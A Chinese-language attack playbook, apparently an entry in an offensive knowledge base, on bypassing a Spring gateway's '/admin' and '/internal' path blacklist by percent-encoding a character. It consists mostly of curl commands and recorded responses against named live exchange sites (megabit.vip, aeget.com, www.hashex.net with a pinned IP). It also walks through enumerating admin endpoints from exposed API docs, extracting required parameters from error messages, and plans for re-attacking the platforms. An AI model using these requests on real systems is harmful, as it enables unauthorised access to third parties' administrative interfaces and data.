# Spring「原始 URI 字面匹配」过滤器 vs 解码后路由 —— /admin 单字符百分号编码绕过

适用：Spring Boot 微服务 + 自研网关/Filter 的路径黑名单，响应体为统一 JSON（本例
CommonResponse(code=-1, msg=ILLEGAL_REQUEST, data=null)）。

## 0. 原理
- 过滤器（或网关）判定：String uri = request.getRequestURI();  // 原始、未解码
  if (uri.contains("/admin") || uri.startsWith(prefix + "/admin")) return ILLEGAL;
- Spring MVC 路由判定：按解码后 path 匹配 @RequestMapping("/admin/...")。
- 两者对编码的处理不一致 => 请求 URI 里把 admin 任一字符写成 %XX，过滤器字符串比对失配，
  路由侧解码后仍然命中控制器。前提是过滤器没有对解码后路径做二次校验。

## 1. 前置条件
- 目标服务前缀已知（本例 /futures/fapi/market，白标平台按业务分 fapi/dapi 等）。
- 无任何认证头、Cookie、签名头（admin 控制器未加鉴权注解时直接可达）。
- 客户端不做路径归一化：curl 必须带 --path-as-is；python 用裸 socket 或
  requests 的 PreparedRequest 直接发原始 path（默认会自动 re-encode / normalize）。

## 2. 基线：确认黑名单确实按字面匹配
curl -sS --path-as-is -H 'User-Agent: Mozilla/5.0' \
  'https://megabit.vip/futures/fapi/market/admin/symbol/all'
# -> HTTP 200 / Content-Length: 55
#    {"code":-1,"msg":"ILLEGAL_REQUEST","data":null}

## 3. 绕过：编码 'a' -> %61
curl -sS --path-as-is -H 'User-Agent: Mozilla/5.0' \
  'https://megabit.vip/futures/fapi/market/%61dmin/symbol/all'
# -> HTTP 200 / Content-Length: 48
#    {"code":-1,"msg":"invalid_tenantId","data":null}
# 说明：过滤器放行 + 请求已落到真实 admin 控制器（控制器在做参数校验，不是网关文案）

## 4. 证明控制器被执行（POST 带空 body 看参数校验文案）
curl -sS --path-as-is -X POST \
  -H 'Content-Type: application/json' -H 'User-Agent: Mozilla/5.0' \
  --data '{}' \
  'https://megabit.vip/futures/fapi/market/%61dmin/depositAndOtc/deposite/list'
# -> HTTP 200
#    {"code":-1,"msg":"tenantId不能为空 | endTime不能为空 | userIds不能为空 | startTime不能为空","data":null}
# 一次性拿到控制器的完整必填参数名，按此补参继续请求即可进入业务分支。

## 5. 交叉验证「Spring 确实按解码后路径匹配」（排除万能放行）
curl -sS --path-as-is -H 'User-Agent: Mozilla/5.0' \
  'https://megabit.vip/futures/fapi/market/%76%31/public/time'
# -> 200，等价于 /v1/public/time。全段编码也能路由 => 解码侧生效，不是过滤器漏放所有路径。

## 6. 第二道过滤器：internal 段同理
curl -sS --path-as-is -H 'User-Agent: Mozilla/5.0' \
  'https://megabit.vip/futures/fapi/market/%61dmin/internal/qzv9x'
# -> 200 {"code":-1,"msg":"ILLEGAL_REQUEST"}   ← internal 段仍有独立过滤

curl -sS --path-as-is -H 'User-Agent: Mozilla/5.0' \
  'https://megabit.vip/futures/fapi/market/%61dmin/%69nternal/cipherbc/receive/list'
# -> 405 Method Not Allowed  path=/%61dmin/%69nternal/cipherbc/receive/list
# 405 来自控制器的方法约束（该接口只收 POST），说明 internal 过滤器同样被绕过、路由已命中。

## 7. 面化：一次扫全
# 路径全集来源（同平台 springdoc 未授权文档）：
curl -sS 'https://megabit.vip/futures/fapi/market/v3/api-docs' -o api-docs.json
# 取 paths -> 筛含 /admin 的 158 条
# 每轮跑两遍做对照：
#   A) 原样 /admin/...       —— 预期 100% 55B ILLEGAL_REQUEST
#   B) /%61dmin/...          —— 预期大部分返回控制器级参数校验 JSON
# 实测：A 158/158 全拦；B 127 条返回参数校验。差额多为该构建下不存在的路径（404）。

## 8. 常见失败原因（按此排查，别急着判死）
1) 双编码 %2561 / %252F：目标无二次解码 -> 404，不是「不可绕过」。
2) 客户端归一化：浏览器/requests/部分代理会还原 %61，回显仍是 ILLEGAL_REQUEST，
   实际没发出编码请求。用 --path-as-is + 抓包确认原始请求行。
3) 只编码大小写不敏感字符不够：要编码的是路径里字面存在的 admin/internal 串本身，
   编码后的字符串必须不再包含该字面量（%61dmin 而不是 %41dmin↔ADMIN）。
4) 返回 404 / SPA index（7717B 之类）：过滤器已绕过，只是该入口域/构建不含 admin 控制器。
   同一平台常有多个白标入口域共享后端但构建不同，换入口域复测（本例 aeget.com 即属此类）。
5) 405 / 400：已经路由到控制器，只是方法或 Content-Type 不对，按控制器的实际签名改。
6) 结构变体 /admin;/x=1/...、/x/../admin/...、//admin/... 一律仍回 55B —— 说明绕过点
   只在「编码 vs 解码」这一层，路径归一化变体是死路，别在上面耗轮次。

## 9. 与已有条目的关系（重要修正）
本库 id=489「AEGET futures market 微服务：internal/admin 路径黑名单不可绕过」在
aeget.com 上得出的「单次 URL 编码不可绕过」结论，只在「该构建无 admin 控制器」这一前提下
成立：过滤器侧其实同样被编码绕过（aeget 上 /%61dmin/symbol/all 已不再返回 ILLEGAL_REQUEST，
只是 404）。再打该平台时先按第 3 步做一次编码对照，不要据 489 直接放弃 admin 面。

## 10. 战果边界（诚实记录）
参数按报错补齐后，后台下一跳返回 404/504，本轮未取到真实后台数据；因此本条只定为
「访问控制绕过」，不声称数据泄露。后续可继续补参、换 POST 方法、或对 405 的 internal 接口
（cipherbc/receive/list）按方法约束重验。

## 11. 第二宿主：www.hashex.net（新市场服务 tiger-biz-quotation）
同一技术在不同白标宿主上复现，注意用 --resolve 命中 vhost（该域与同 IP 其他站共用 443）：

```bash
IP=47.237.193.252
B='https://www.hashex.net/futures/fapi/market'
# 基线：被网关黑名单拦
curl -sk --path-as-is --resolve www.hashex.net:443:$IP \
  "$B/admin/banner/list"
# -> 200 / 55B {"code":-1,"msg":"ILLEGAL_REQUEST","data":null}

# 绕过：Spring 已按解码路径匹配到 POST handler
curl -sk --path-as-is --resolve www.hashex.net:443:$IP \
  "$B/%61dmin/banner/list"
# -> 200 / 117B {"timestamp":"...","status":405,"error":"Method Not Allowed","path":"/%61dmin/banner/list"}

# 换对方法 -> 进入控制器参数校验
curl -sk --path-as-is --resolve www.hashex.net:443:$IP -X POST \
  "$B/%61dmin/banner/list?platform=web"
# -> 200 / 45B {"code":-1,"msg":"invalid param","data":null}

# 第二个 admin 控制器同样可达
curl -sk --path-as-is --resolve www.hashex.net:443:$IP \
  "$B/%61dmin/channel/user/list?page=1&size=2"
# -> 200 / 42B {"code":-1,"msg":"invalid_id","data":null}
```

对照（阴性，证明不是归一化绕过）：/admin;/x=1/banner/list、/x/../admin/banner/list、
//admin/banner/list 在 hashex 上仍全部返回 55B ILLEGAL_REQUEST。

判读：55B=拦；405=路由命中但方法错；{"code":-1,"msg":"invalid param|invalid_id"}=
控制器已在跑参数校验（绕过成立）；404/SPA=该宿主构建无此控制器，换域。
hashex 这条同样卡在参数校验，未取到 code=0 数据。
